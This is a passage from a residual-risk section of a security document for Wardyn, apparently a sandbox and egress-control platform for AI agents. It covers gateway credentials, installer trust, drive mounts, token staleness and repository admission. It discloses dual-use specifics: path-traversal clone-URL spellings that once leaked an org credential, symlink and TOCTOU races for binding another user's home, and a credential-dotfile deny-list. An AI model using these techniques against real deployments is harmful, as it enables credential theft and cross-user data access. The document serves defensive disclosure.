    - The person's own OAuth token is sent to the provider's `base_url` host instead of `api.anthropic.com` (the sink pins the token to that host, and the run's transport MITMs it there).
    - Once configured, the live credential (`buildInjector`'s minted grant) is sent to that host on every model call.
    - Gateway-side retention, logging or forwarding of the plaintext key is outside Wardyn's boundary entirely.
    - That is the same trust an operator extends to any corporate proxy they nominate (`upstream_proxy_url`), stated explicitly because a model credential is higher-value than most.
    - Bounded on every other axis: validated at provider save (`https://` only, no userinfo, the gateway host must not equal the public provider host, loopback/link-local/metadata/unspecified/multicast/NAT64-embedded literals refused — RFC1918/CGNAT is the expected shape).
    - Only the brokered `/wardyn/llm/*` route (`Proxy.gatewayTarget`) resolves or dials the gateway with the relaxed per-request vet, so there is no rebinding window on THAT path.
    - A sandbox naming the gateway host on an ordinary CONNECT/MITM path is treated like any other.
    - `Proxy.egressTarget`/`Proxy.vetHost`: policy plus the unconditional private-IP guard apply unchanged, so a private-address gateway named by HOSTNAME stays unreachable without its own `SiteConfig.InternalHosts` declaration.
    - And `planArtifactRedirect`'s veto keeps an artifact-registry redirect from colliding with the same host.
    - **Literal-IP ceiling:** a gateway configured by IP LITERAL (`https://10.40.1.5/v1`) must be listed by that literal in `allowed_domains`.
    - And an exact literal-IP entry is honoured by `evaluate`'s step 0 (`Policy.AllowsLiteralIP`) BEFORE the private-IP guard.
    - So the gateway box is then reachable from the sandbox on every port over a plain CONNECT (no credential rides that path; injection only happens on the brokered route).
    - Prefer a hostname gateway.

    </details>

30. **`/healthz` is anonymous and now also names the k8s substrate's NetworkPolicy posture, not merely its confinement classes.**
    - `handleHealthz` already discloses `confinement_classes` to any unauthenticated caller; it now adds `network_policy` (`k8sNetpolVerdict`'s "enforced"/"unenforced"/"acknowledged"), present only on a k8s substrate.
    - Same disclosure class as the fields beside it — a runtime posture fact, not a credential or a topology detail.
    - And it lets an operator's own monitoring catch an unenforced-but-allowed cluster without an admin token.

31. **Directory autocomplete grants the control plane read of the WHOLE directory, and the daemon dials out to get it.**
    - `WARDYN_DIRECTORY_PROVIDER=entra` (§I) authenticates `internal/directory`'s connector as an application against Microsoft Graph, which can enumerate every user and group in the tenant — not a scoped slice.
    - And it makes wardynd itself reach `login.microsoftonline.com:443` and `graph.microsoft.com:443`, outside the egress sidecar and outside any run policy.
    - Default OFF, consented by a tenant admin in Entra rather than by Wardyn, exposed only on the `securityOps` tier (`handleDirectorySearch`), cached 60s in memory and never persisted, and retracted by unsetting one variable.
    - But while it is on, a compromised control plane reads the org chart.
    - And per-search audit is deliberately ABSENT (one row per keystroke would log every name an admin looked up), so the audit trail records connector failures, not who was searched for.

32. **The one-line installer trusts the release ORIGIN: the compose definition has no digest, and every other check it makes is same-origin.**
    <details><summary>Details</summary>

    - [`install.sh`](../install.sh) pulls [`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml) from the release tag on `raw.githubusercontent.com` and writes it into `${WARDYN_HOME}` unverified.
    - And that file decides which images run, which ports publish on which interface, whether `WARDYN_LOCAL_MODE` is on, and what is bind-mounted.
    - An earlier wording of this residual said everything else the installer places *is* verified.
    - That overclaimed, in three places:
      - The CLI binary is hash-checked, and fail-closed (`install_cli` computes `sha256_hex` and dies on a mismatch rather than installing it) — but against a `SHA256SUMS` fetched from the SAME `releases/download/${VERSION}` base as the binary.
        - That defeats a corrupted or swapped asset, not a tampered release, which would serve a matching list.
        - `install_cli` never fetches `SHA256SUMS.sig` or `SHA256SUMS.pem`: the `cosign verify-blob` in [`docs/VERIFY.md`](../docs/VERIFY.md#5-verify-the-release-assets) §5 is the OPERATOR's manual step, and the installer runs no cosign at all.
      - The images are pulled by TAG (`docker compose pull`, and `mint_age_key`'s `docker run … -gen-age-key` before it).
        - They are cosign-verifi**able** by the operator ([`docs/VERIFY.md`](../docs/VERIFY.md#1-verify-the-signature) §1); the installer verifies none of them.
        - `docker compose pull` covers exactly the three DEFAULT-PROFILE services (`wardynd`, `postgres`, `registry`).
        - The proxy sidecar and the three agent images sit behind the `build-only` profile in the compose file and are pulled by wardynd itself at the first run.
        - So four of the seven images a default install runs (three services, the proxy sidecar and three agent images) arrive long after the install transcript has scrolled past ([`docs/VERIFY.md`](../docs/VERIFY.md#6-what-the-one-line-installer-checks--and-what-it-leaves-to-you) section 6 bullets 2-3).
      - So on a fresh install the FIRST foreign code to execute on the box is the wardynd image's `-gen-age-key` entrypoint, which `mint_age_key` runs to mint the secret-store key.
      - That is before `docker compose up -d --no-build`, and before the operator has read the compose file or anything else.
      - **From a CLONE the same images also run HOST-NATIVE, outside any container.**
        - [`scripts/up.sh`](../scripts/up.sh)'s pull-first path is the `make setup` equivalent of the above.
        - And its `seed_host_proxy` copies `/host/wardyn` out of the `wardynd` image to `bin/wardyn` and EXECUTES it on the host to detect the operator's proxy settings — a plain host process.
        - So none of §3's confinement applies to it, and the bullet above (a container entrypoint) does not describe it.
        - Narrowed for 0.7 rather than only documented.
        - That path now runs `cosign verify` + `cosign verify-attestation --type cyclonedx` against the release-workflow identity itself when `cosign` is on PATH, REFUSES an image that fails and falls back to building from source.
        - And it names the gap out loud when `cosign` is absent instead of announcing "cosign-signed, SBOM-attested" as it used to.
        - `WARDYN_BUILD_LOCAL=1` removes the pull, and with it this residual.
    - **The optional image build adds one more unverified input.** If the operator answers yes to the closing offer, `offer_claude_image` fetches the release tag's source archive from `github.com/<repo>/archive/refs/tags/<tag>.tar.gz` over TLS, checks nothing beyond TLS and the presence of the Dockerfile, and runs `docker build` on it. That matches the compose file's rule, not the CLI's, because the archive is not a signed release asset. The image it builds is local and unsigned, and the archive is deleted after the build.
    - Accepted for 0.7 on one honest ground, stated as what it is: `curl … | sh` is a decision to trust this project's release origin for one command, and this installer does not pretend to be more than that.
    - What it fetches stays on disk, except the optional build's source archive — `${WARDYN_HOME}/docker-compose.yaml` is short plain YAML, and [`docs/VERIFY.md`](../docs/VERIFY.md#6-what-the-one-line-installer-checks--and-what-it-leaves-to-you) says plainly which checks are the operator's to run against it afterwards.
    - The fix is a `SHA256SUMS` row for the compose file plus a signature check the installer performs itself.
    - `TestInstallSh_ComposeFetchIsVerified` and T6 of [`scripts/test-install-sh-trust.sh`](../scripts/test-install-sh-trust.sh) pin this accepted-risk state today and flip to enforcing the fix the moment `WARDYN_EXPECT_COMPOSE_DIGEST=1` is set (#463).

    </details>

33. **A `host_path` user drive extends trust to whoever administers the host and the share; Wardyn bounds the PATH, not the tree.**
    <details><summary>Details</summary>

    - Wardyn never performs the share mount and never holds a share credential — the operator mounts the export host-side and Wardyn binds one person's subdirectory of the result.
    - What that buys is checked and real: the operator/MDM-set `WARDYN_USER_DRIVE_HOST_ROOTS` ceiling on the `EvalSymlinks` real path, the ordinary bind deny-list, the credential-dotfile list of §4.4 on that same real path, a refusal when the source resolves to the configured root rather than a subdirectory, and a refusal when the resolved directory's own NAME is not the home the resolver derived, applied at the last moment before `ContainerCreate` (`UserDriveMountSourceCheck`, `Driver.driveMount`).
    - **That last rule closes the DIFFERENTLY-NAMED sibling-symlink case, and only that case.**
      - One person's home replaced host-side by a link to another's — `alice` → `../bob` — is refused.
      - The assertion is deliberately on the BASE NAME rather than on the whole path, because a share may legitimately file its homes in subdirectories of its root (`<root>/alice` → `<root>/2024/alice`).
      - And the price of that is exact: a link onto a SAME-NAMED directory nested inside another principal's home (`<root>/alice` → `<root>/bob/alice`) satisfies all three checks.
      - It is inside the deployment ceiling, inside this drive's own `host_root`, and its resolved base name is still `alice`.
      - So Wardyn binds a directory sitting within bob's tree.
      - Nothing in the product tells that shape apart from the legitimate `2024/alice` one, which is the point: the rule bounds the NAME, not the tree, and the tree is the share administrator's to arrange.
      - What is NOT closed is everything ABOVE the path.
      - And the isolation is bounded by the OTHER mount ceiling as well.
      - A `WARDYN_USER_WORKSPACE_ROOTS` entry that names, contains, or sits inside a drive's root lets a member onboard the share as a WORKSPACE and bind it whole, every home included, through a surface that consults no drive allocation.
      - That pair earns a boot WARNING and not a refusal (`MountCeilingOverlapWarnings`), so a deployment configured that way keeps the hole; §4.6 states the argument.
      - Whoever administers the share decides what is in it.
      - A host-side bind mount of one home over another, hard links, an export re-pointed at a different tree, or per-directory modes that make every home world-readable are all invisible to a path check.
      - And a host-level compromise reads the whole export.
      - Isolation between people is the BIND OF THE SUBDIRECTORY, never the uid — every sandbox is uid 1000 by construction, and NFS `AUTH_SYS` trusts the client's uid.
      - So the documented shape is a Wardyn-DEDICATED export squashed to that uid with `0700` per-person directories, not a corporate home tree.
      - An SMB service account's reach is likewise the blast radius of a host compromise.
      - Existing corporate homes owned by per-user uids are supported read-only where uid 1000 can read them.
      - Where it cannot, Wardyn does NOT refuse — the directory only has to EXIST for wardynd's own uid (`driveShareBindFailure`), so the mount succeeds and the agent sees permission denied at first access.
      - Kerberos, `multiuser` SMB and per-user uids are deferred with their migration cost named (a uid-agnostic rebuild of all five agent images, `userns-remap` interactions, and the credential-staging binds re-owned per run).

    </details>

34. **Older drive names can collide. Identity checks refuse mismatched storage, with the startup and removed-hold exceptions below.**
    - An old-scheme name is `wardyn-drive-<drive-slug>-<home>`. Both fields admit `-`, so drive `eng` + home `us-bob` and drive `eng-us` + home `bob` name one object.
    - Since `0067` every new drive names its objects by its fixed-width id (`DriveObjectSchemeID`), so `<home>` starts at a fixed offset. A row keeps the scheme it was created under, because neither substrate can rename storage.
    - A fail-closed identity check bounds the old scheme: `driveClaimIdentity` refuses a claim whose `wardyn.drive` / `wardyn.home` labels are not this run's, and `driveVolumeAdoptable` refuses another drive's volume.
    - A collision the identity check catches costs one of the two people a refused run; the remedy is distinct home names.
    - A run checks a drive's object before its proxy starts and mounts it by name later. In between, a reclaim can remove it and another person's first run make one under that name (an old-scheme collision, or a reused `home_override`).
    - On Kubernetes the run reads the claim again before the agent pod is made and once its main container runs, and refuses one that is gone, deleting or another UID (`recheckDriveClaims`).
    - On Docker a never-started container with no network mounts each checked volume, read-only and `NoCopy`, until teardown (`pinDriveVolumes`), so a reclaim answers "in use"; a volume whose labels changed before that is refused. A drive's seed, which writes into an empty volume, is made only after it.
    - A reclaim is refused while one of that person's runs is STARTING (`handleReclaimUserDrive`).
    - Left: on Kubernetes a replaced claim is mounted from the main container's start until the second read refuses the run, and a process from the run's image (its idle shell, or an interactive run's workspace preparation) can read and write it until the teardown.
    - On Docker the hold's mount makes a volume removed after its check again, empty and with this drive's labels, so no other drive adopts it; the run goes on, or is refused if the checked volume carried other labels.
    - `docker rm`, `docker container prune` or `docker system prune` removes a hold (a prune counts it as stopped). The run then no longer blocks a reclaim, and its seed and agent mounts after it go by name unchecked.
    - Those mounts can then take a volume another person's run made under the name: a cross-mount. The gap is the rest of the run's create; for a krun run it lasts until its first Exec.
    - The STARTING read and the reclaim are two steps, not one transaction, and the read covers only the person reclaimed; the checks above hold another person's run.

35. **The credential-dotfile deny-list now matches a DRIVE's real path too, and that is the whole of what it covers.**
    <details><summary>Details</summary>

    - The list §4.4 applies to member mount sources (`.ssh`, `.aws`, `.claude`, `.kube`, `.config/gh`, …) runs on a drive's resolved `host_root` as well (`DeniedUserSegment` inside `UserDriveHostRootCheck`).
    - So a share whose mount point is or traverses a credential directory — or a symlink that lands in one — is refused at authoring and again at bind time.
    - And the claim residual #25 makes about member mounts is now true of drives.
    - It closes nothing beyond that: a drive inherits residual #25's TOCTOU **identically**.
    - Both the roots and the deny-list are checks made at CHECK TIME only: they say nothing about what the runtime resolves after them.
    - The roots are operator/MDM-set.
    - And containment is **PER DRIVE**, evaluated at CHECK TIME.
    - `runner.UserDriveHomeWithinItsRoot` asserts the symlink-resolved source is a strict subdirectory of THIS drive's own `host_root` — carried onto the mount from the resolved row, and an absent one is a refusal rather than a skip.
    - That is on top of `UserDriveMountSourceCheck`'s ceiling over the whole root LIST and the base-name rule.
    - So a home in one drive replaced host-side by a link into another drive's root is refused even when both roots are configured.
    - And a deployment may run as many `host_path` drives inside a root as its layout needs.
    - **What is left is the window, not the rule.**
      - Every one of those checks runs on the `EvalSymlinks`-resolved path, and what is handed to `ContainerCreate` is still the LEXICAL `<host_root>/<home>` source, which the daemon resolves again for itself.
      - Validate and create remain two operations, so a host-root attacker who re-points the home in between binds whatever that second resolve finds.
      - The check is placed as late as this process can look, immediately before the create, and the deny-list matches the post-`EvalSymlinks` real path at that moment. Neither holds the target the runtime resolves afterwards, so a won race can land outside the roots or on a credential directory.
      - The race is not deterministically testable and no test claims to cover it.

    </details>

36. **A drive's SIZE is an allocation Wardyn never enforces, on any substrate.**
    <details><summary>Details</summary>

    - Published in the product's own frozen words, rendered verbatim by the console and the docs:

    > Wardyn never enforces a drive's size itself. On Kubernetes the size is the volume request and the storage class decides whether it binds — block disks do, network-share provisioners do not. On Docker a managed drive has no byte cap, the same gap disk_mib has. A share is bounded by its own quota. The size you see is the allocation, not a guarantee.

    - Every drive therefore carries an `enforcement` value naming who, if anyone, binds the bytes (`types.StorageEnforcement`: `filesystem`, `request`, `external`, `none`) — `request` for a managed claim, `external` for a share, `none` for a Docker volume.
    - And that value is on the `run.drive.mount` audit row beside the mount, so a later dispute reads the size with its caveat attached.
    - **Marketing and UI must not call a drive's size a quota or a limit.**
    - Concretely: a member with a writable drive can fill the node's or the share's storage, and nothing in Wardyn stops them.
    - `--storage-opt size` caps only a container's writable layer, never a volume, and an XFS project quota needs `CAP_SYS_ADMIN` the control plane must not hold.
    - The closest real mitigations are the storage class (block, not network-share), the share's own quota, and a namespace `ResourceQuota`.
    - **Accepted with a recipe, on Docker.**
      - `CAP_SYS_ADMIN` is what the control plane must not hold, not a statement that a `docker_volume` drive's bytes cannot be bound at all.
      - [`docs/OPERATIONS.md`](../docs/OPERATIONS.md#user-drives-on-docker) ("User drives on Docker") now carries the XFS project-quota recipe an OPERATOR runs on the host, outside the control plane, the case `types.StorageEnforcementFilesystem` was reserved for.
      - Wardyn still reports `enforcement: none` on the wire (v1 does not detect an operator-applied quota), and the recipe is opt-in per deployment, not a default.
      - The residual is that byte enforcement remains something an operator must choose to set up, never something Wardyn verifies is in place.

    </details>

37. **Renaming a drive created before migration `0067` (object scheme `slug`) orphans every object already provisioned under it, on BOTH substrates; both the API and the console ask for a confirmation first.**
    <details><summary>Details</summary>

    - A drive created since `0067` names its objects by its fixed-width id (residual 34), so renaming one moves nothing and is not flagged (`driveNameMovesTheObject` asks `DriveObjectName`).
    - On a slug-scheme drive, a managed claim's name folds the drive's slug, so a rename changes the name every FUTURE claim is created under.
    - The claims already provisioned keep their old names, keep the member's data, and are never looked up again.
    - Each person's next run provisions a fresh, EMPTY claim under the new name, and the work looks lost to them.
    - Nothing deletes the old claims, on purpose (Wardyn holds no `delete` verb unless the operator turns on `drives.reclaim.enabled`, and a rename must never be able to destroy storage), and the reclaim is documented.
    - The claims carry the drive row's **id** rather than its name precisely so a label selector still finds them.
    - And [`docs/OPERATIONS.md`](../docs/OPERATIONS.md#user-drives-on-kubernetes) "User drives on Kubernetes" carries the `get pvc -l` and `delete pvc` recipe to move the data and reclaim the object.
    - **The API no longer performs it quietly.**
    - A rename of a slug-scheme drive — like any change to `backend`, `home_template` or `host_root` — on a drive that already has grants is a **409** naming what changes and how many allocations move, unless the request carries `?confirm=rehome` (`driveRehomeGuard`).
    - And the `drive.write` row carries `rehomed: true` so the log distinguishes a cosmetic edit from one that moved somebody's storage.
    - The console shows that 409 in a confirm dialog and retries with `?confirm=rehome` only on confirmation; the runbook above reclaims the orphans.
    - **Docker is no longer exempt.**
      - On a slug-scheme drive, a managed volume's name folds the drive's slug exactly as a claim's does, so a rename orphans volumes the same way.
      - The old ones keep the data, are never looked up again, and each person's next run creates a fresh empty volume under the new name.
      - They stay findable by the label the name does not carry (`docker volume ls --filter label=wardyn.drive=<drive id>`, "User drives on Docker"), which is why the id is labelled rather than the name.
      - A `home_template` change hands each member a fresh, empty object at their next run (the old ones findable by `wardyn.drive` on managed backends only), and a `host_root` change binds a different tree under the same names.
      - The 409 above covers all five identity columns (`backend`, `home_template`, `host_root`, `name` and `object_scheme`; `driveIdentityFields`), so no such change is silent.

    </details>

38. **A per-user API token's role AND group snapshot are bounded-stale, not frozen — the residual narrows to a human who never signs in again, the same shape as the SSH analogue (#15).**
    <details><summary>Details</summary>

    - `0045_api_tokens.sql` stamps `role` and `groups` from the minting session ([`internal/api/apitokens.go`](../internal/api/apitokens.go)).
    - And every request the token authenticates republishes them through `withHumanIdentity`, so downstream the bearer is that human as they were at mint time, or at their most recent sign-in since, whichever is later.
    - The token lane gained the login hook the key lane had since `0046` in two steps: first ROLE only, then #152 widened it to the group half too.
    - `oidc.Config.OnLogin` now fires `store.RefreshAPITokenIdentity` beside `store.RefreshSSHKeyRoles`.
    - And it re-stamps `role`, `groups` AND `groups_truncated` together in one UPDATE — never role alone — so the demoted human's own next sign-in reaches every unrevoked token they hold on BOTH halves at once.
    - `groups_truncated` is bound from the exact same session-completeness signal the new session cookie carries (`sessionGroups`, [`internal/auth/oidc/derive.go`](../internal/auth/oidc/derive.go)), never defaulted or inferred.
    - A `NULL` or a genuinely incomplete snapshot still reads as truncated downstream, never silently flipped to complete by the refresh itself.
    - What did NOT move: unless the operator sets `WARDYN_ROLE_STAMP_TTL` (off by default; it refuses a token whose stamp is older until its owner signs in again) nothing bounds the stamp's age the way `WARDYN_SSH_ROLE_TTL` bounds a key.
    - And a human who never signs in again is re-stamped never.
    - Since 0.8.6 a token can end on a clock instead (`api_tokens.expires_at`, capped for new tokens by `WARDYN_API_TOKEN_MAX_TTL`), but only one minted with a TTL or under a cap.
    - Every token minted before 0.8.6, and every token minted with neither a requested `ttl_seconds` nor a deployment cap, never expires.
    - So a power that derives from a stale group snapshot — a capability grant or governance profile bound to a group they have left, or an admin/`security_admin` role they were demoted out of — survives exactly until that human's next login or the token's expiry, and for someone who has left the organization and will never sign in again, that is indefinitely for a token with no expiry.
    - Since 0.7 stamps `security_admin` verbatim, a human demoted out of that tier keeps — through any token minted while they held it, until their next sign-in or an explicit revoke — profile authoring and assignment, capability-grant writes, session and token revocation, escalated approval decisions on anyone's run, workspace `approved_egress`/`denied_egress` writes, and audit-chain verify.
    - It gains nothing the tier itself lacks: a token is never a shell, never an attach ticket on a foreign run, and no capability grant widens it to admin (`TestCapabilityGrantsNeverReachTheAdminTier`).
    - Since 0.7 the demotion itself also ends it early.
    - A People-page role-mapping write or delete that takes a tier away from a value revokes the affected principals' unrevoked tokens in the same call ([`internal/api/apitokens.go`](../internal/api/apitokens.go), `revokeDemotedRoleSnapshots`).
    - So the window for a demotion performed through that surface closes at the edit rather than at the demoted human's next sign-in.
    - The residual that remains is the same shape #15 already has.
    - A human who never signs in again.
    - And any change made outside the People page — a chart-map edit or an IdP-side group removal — which still waits for that human's next login or an explicit revoke.
    - Since 0.8 a token also carries its holder's user type (`api_tokens.user_type`), re-stamped at the same login.
    - And a People-page edit that changes the type a value derives revokes every live token still carrying the old type that names the value or whose group snapshot is unanswerable (`revokeDemotedRoleSnapshots`, the type arm).
    - The chart-remap arm of this residual is the same shape.
    - A type change made in `WARDYN_OIDC_ROLE_MAP` happens at boot with no before/after edit.
    - So no revocation fires and a token runs under its old type — wider or narrower than its holder now is — until that holder's next sign-in or an explicit revoke.
    - A boot-time diff of the chart map against a persisted copy would close it; none is built.
    - The type arm is also keyed on the edited value's own pre-edit type against each token's stamp, not a per-token re-derivation the way the tier arm (`tokenLosesTier`) is.
    - A holder whose effective type shifts because a DIFFERENT, higher-priority group was the one actually edited keeps a stamp that never equalled the edited value's old type, so nothing revokes it.
    - And a value whose own prior derivation was empty (a refused sign-in, not `standard`) revokes nothing even though the edit now retypes a holder through it.
    - Same shape as the chart-remap residual above: it closes at the holder's next sign-in or an explicit revoke.
    - **The remediation exists, is the only one, and has to be invoked deliberately.**
      - `GET /api/v1/tokens` lists every live token with its owner and `last_used_at`; `DELETE /api/v1/tokens/{id}` revokes one.
      - `POST /api/v1/sessions/revoke` with `{"sub":"<sub or email>"}` revokes a human's sessions AND every unrevoked token they hold in one call — naming either identity, because on an IdP whose `sub` is an opaque per-app identifier the operator knows the email.
      - Sign-out is server-side: the browser session cookie is a stateless signed value, so sign-out writes the same per-person session cut as 'sign out everywhere' (ordered by the revocation sequence), and a replayed copy is refused.
        - Residuals: the cut is per person, not per cookie;
        - a session signed in before the 0176 upgrade is time-compared until it expires;
        - a sign-out whose cut cannot be written clears the cookie in the caller's browser only and says so (503).
      - All three are admin or `security_admin`.
      - The `session.revoke` row's `tokens_revoked` count is the receipt that the identifier matched a person: sessions are stateless and cannot be counted, so a zero there against someone you believe holds tokens means you named them wrong.
      - Unless `WARDYN_ROLE_STAMP_TTL` is set, nothing ages a token out short of a sign-in.
      - So offboarding — or any change that must take effect before that human's next login — must revoke explicitly ([`docs/OPERATIONS.md`](../docs/OPERATIONS.md#per-user-api-tokens-stop-sharing-the-admin-token), "Per-user API tokens").
      - The TTL bounds the stamp's age, not its freshness.
      - A demotion made only at the IdP still waits for the TTL or the next sign-in, and Wardyn holds no IdP credential to re-derive a role sooner.
      - The console session has the same shape: a signed cookie that never re-contacts the IdP, ending at the ID token's expiry or `WARDYN_OIDC_SESSION_TTL` after sign-in.
        - With `WARDYN_OIDC_SESSION_RENEW_CAP` set, console use extends it up to that cap after sign-in; boot refuses either above 24 hours.
        - Renewal never moves the sign-in time revocation and `WARDYN_ROLE_STAMP_TTL` are measured from.
        - A holder of a copied cookie can keep it in use up to the cap; `WARDYN_OIDC_SESSION_IDLE_TIMEOUT` bounds an unattended browser, not that.

    </details>

39. **A group claim the IdP FILTERS is indistinguishable from a complete one, so a shrink-the-claim workaround loses grants silently.**
    <details><summary>Details</summary>

    - Wardyn marks a group snapshot partial in exactly two cases: entries dropped at the cookie byte cap, and the IdP's overage pointer (`_claim_names`, the claim withheld entirely) — `sessionGroups`, [`internal/auth/oidc/derive.go`](../internal/auth/oidc/derive.go).
    - Both are LOUD downstream.
    - The ceiling resolver treats the identity as unanswerable and refuses rather than resolving on a partial list.
    - An unresolvable DENY refuses too.
    - And since the drives merge a group-tier drive allocation refuses the mount on the same bit (`driveWithUnusableGroups`, [`internal/api/user_drives_resolve.go`](../internal/api/user_drives_resolve.go)) — three consumers, all fail-closed.
    - A claim the IdP was CONFIGURED to narrow sets neither bit: it is complete by the IdP's account and merely smaller.
    - Entra's `groupMembershipClaims: "ApplicationGroup"` — the option Microsoft recommends for the token group limit — emits only groups assigned to the application and excludes nested membership, and group-based App Role assignment reaches direct members only.
    - Either way a governance assignment or a group-subject capability grant keyed on a group the member reaches transitively stops matching, with no refusal, no audit line and no `groups_snapshot_stale`.
    - The token carries no signal that anything was filtered, so there is nothing Wardyn could check.
    - **STILL OPEN AT 0.8 — a stated ceiling, not a gap awaiting a fix.**
      - The remedy is procedural and the burden is the operator's.
      - Re-key group-subject grants and group-tier assignments onto a directly-assigned group or onto the user BEFORE changing the claim configuration, then verify against a real login's `session_groups` (`GET /me/capabilities`) rather than against the IdP's UI.
      - [`docs/operations/capabilities.md`](../docs/operations/capabilities.md#re-key-before-changing-the-claim), "A third cause of a partial snapshot", carries the procedure.
      - User-subject rows are the only shape a claim-configuration change cannot silently break.
      - Closing this needs a signal the IdP does not send; the nearest approximation is warning when a group-subject row stops matching anyone, which is not built.

    </details>

40. **Workspace-provider admission is URL-PREFIX matching over a clone URL, not a repository ACL.**
    <details><summary>Details</summary>

    - 0.7.2's provider policy bounds which repositories a run may clone.
    - Every derived clone URL is resolved against the org's `workspace_providers.git` rows (`admitRepoURL`, [`internal/api/workspace_providers.go`](../internal/api/workspace_providers.go)) at **ten doors**.
    - Workspace create, update, scan and build; `POST /sources`; run create over the RESOLVED spec; the legacy single `repo` field; `devcontainer_repo`; and the two SERVER-SIDE launchers (record and source-scan) that create runs without passing either request-path gate.
    - The census test over `Store.CreateRun`'s callers is what keeps that last pair honest.
    - What the rule actually is: a row's `base_urls` are normalized and matched as PATH PREFIXES on the same host, so `https://github.com/acme` admits every repository under that org and cannot admit a subset of it.
    - Wardyn does not read the forge's own permissions, so admission says "this address is inside an allowed prefix", never "this principal may read this repository".
    - The forge's ACL is still the only thing that decides the latter, and a credential lane that reaches a repo the prefix admits reaches it.
    - A prefix comparison is worth exactly as much as the agreement between the path the SERVER compares and the path the CLIENT clones, and that agreement is now enforced rather than assumed.
    - The traversable spellings are refused at the one parse every door resolves through — any percent-escape, any backslash, any empty, `.` or `..` segment, in all three URL forms.
    - And the same rule is a `400` at both write doors.
    - Before that, `/acme/../evil` and `/acme%2Fevil` both read as inside `https://github.com/acme` (the server compares decoded, git squashes client-side) and the `pat` lane then minted the acme organisation's credential for the traversed repository.
    - **An SSH clone URL is matched at HOST level only** — `git@ssh.dev.azure.com:v3/org/...` carries no path comparable to a base URL's, so org-path scoping is a documented v1 ceiling on that shape (`cloneTarget`, same file).
    - A row narrowed to one org still admits every repository on that host over SSH.
    - Precedence is BY HOST (a kind cannot be derived for a self-hosted forge): a present row, enabled or disabled, CLAIMS its hosts and then decides them, kind-wide on `github.com` and `dev.azure.com`/`*.visualstudio.com`.
    - One consequence worth stating: a row added ONLY for a GHES host still claims `github.com` kind-wide.
    - So a deployment that adds GHES and lists only its own base URL stops admitting public-github repositories it admitted the day before.
    - With NO rows every predicate is a no-op and the deployment admits exactly what 0.7.1 admitted.

    </details>

41. **A provider row's `lanes` bound which credential lane a run may use — never what that credential itself can reach.**
    <details><summary>Details</summary>

    - Dropping `pat` or `ssh` from a row drops the matching grant's wiring at every grant site (and, for `pat`, the ADO egress bundle that arm would have added with it).
    - It does not narrow the credential.
    - A `git_pat` carries whatever scope the operator issued it with.
    - There is no GitLab or Azure DevOps Server equivalent of a repo-scoped installation token (Azure DevOps Services gets a run-scoped one through `minted_pat`, residual #62).
    - And the default never-resident PAT broker (asset #4, and the `git_pat` row of §5's credential table) makes it NON-RESIDENT, never least-privilege.
    - So a provider row narrowing `base_urls` to `https://dev.azure.com/acme` bounds the URLs a run may *ask* to clone.
    - The PAT behind the `pat` lane still carries the operator's whole scope on that host.
    - And under the `WARDYN_GIT_PAT_BROKER=off` escape hatch the PAT VALUE is resident in the sandbox for the life of the run: since 0.10.0 on an operator's run only, since a member's run is refused (`git_pat_broker_off_resident`), and `WARDYN_GIT_PAT_BROKER_OFF_REFUSED`, on by default since 0.11.0, refuses operators' runs too.
    - Read this residual together with #40.
    - The provider policy is a bound on ADDRESSES, the forge's ACL and the PAT's own scope are the bound on ACCESS, and 0.7.2 adds the first without touching either of the others.
    - **[0.8.2] On an Azure DevOps row the shared `pat` and `ssh` lanes are refused at both write doors and their stored credentials are deleted at first start.**
    - **So the operator-wide PAT this residual describes no longer exists there.**
    - **Each person's run carries a credential in that person's own name instead.**
    - **And residual #62 is what replaces it.**
    - The residual is unchanged for GitLab and GitHub PAT rows.

    </details>

42. **The private-IP denial memo is per run and bounded at 64 entries, so a name that becomes public mid-run stays refused until the run ends.**
    <details><summary>Details</summary>

    - 0.7.2 answers an identical repeat of a `builtin:private-ip` refusal straight out of a per-run memo — byte-identical 403, no re-resolve, no second audit row — because that one verdict cannot change its mind inside a run.
    - The `internal_hosts` lift that would lift it is compiled into the sidecar's config at dispatch and read once at startup.
    - Two bounds and their costs.
    - (i) The memo's keys are `host:port` strings the SANDBOX chooses.
      - So it takes a ceiling it cannot be pushed past — `privateIPMemoMax = 64` ([`internal/egress/proxy/private_ip_memo.go`](../internal/egress/proxy/private_ip_memo.go)), evicting the least-recent entry, which costs nothing but a re-resolve and a fresh row on that host's next attempt.
    - (ii) The memo is per RUN, so a hostname whose address genuinely changes from private to public mid-run keeps being refused for the rest of that run.
      - The remedy is the one the 403 itself gives — declare it under `internal_hosts` — and a NEW run re-resolves from scratch.
    - Nothing else is memoed, deliberately: `builtin:resolve-failed` is a DNS fault that may clear on the next attempt and an approval-pending hold is waiting for a human, so both must keep asking.
    - (iii) The memo is asked BEFORE the approval flow, so a retry against an address no `internal_hosts` entry can open never spends a human decision on a host that would be denied anyway.
      - The ordering is the bound: an operator's approval queue is a scarce resource, and a refusal that cannot change its mind must never be able to fill it.
    - The evidence cost is one summary row carrying the repeat count in place of N identical rows, which is the trade this residual buys.

    </details>

43. **Not every post-resolution address refusal can be lifted, and 0.7.2 stops saying otherwise.**
    - Only the private/reserved-range class (RFC1918/ULA/CGNAT) is liftable, and only through `internal_hosts`.
    - Loopback, link-local (including the `169.254.169.254` metadata address), Azure's WireServer `168.63.129.16` on every port, multicast, NAT64- and IPv4-compatible-embedded and the other reserved ranges are refused unconditionally.
    - The guard class now rides out of address vetting into the denial body.
    - And the never-liftable classes get their own sentence with NO site-config remedy and NO lifetime clause, because there is nothing to change and a new run would change nothing.
    - Both variants keep rule source `builtin:private-ip` and `X-Wardyn-Egress-Retry: never` — both are final.
    - And both bodies are now golden literals, so the next widening of the guard cannot quietly re-merge them.
    - What is NOT bounded: the class names a RANGE FAMILY, not the address, by the same disclosure rule the rest of these bodies follow.

44. **A run's end cancels its pending approvals from all THREE terminal writers, and the cascade is still best-effort.**
    - An approval left `PENDING` by a run that has ended is decidable.
    - And an `always` approve on one replays into the workspace allowlist on behalf of a sandbox that is gone — a widening with no asker, which is what the `CANCELLED` state exists to stop.
    - 0.7.2 audited the writers rather than trusting the claim.
    - `STOPPED` has exactly one writer (the idle reaper), which ran the credential-revoke half of the terminal cascade and none of the approval half.
    - And an idle-stopped run is typically idle *because* its agent is parked on a `wait_for_review` hold, so that was the arm most likely to strand one.
    - Completion, failure/kill and the idle reaper all cascade now, as does a run failed while already `RUNNING` (three dispatch call sites take that arm with the sandbox and the sidecar up).
    - And a source-scanned census freezes the writer set so a fourth reds a test rather than a queue.
    - The residual: the cascade is best-effort by design — a failed `CancelForRun` is logged and audited, never retried.
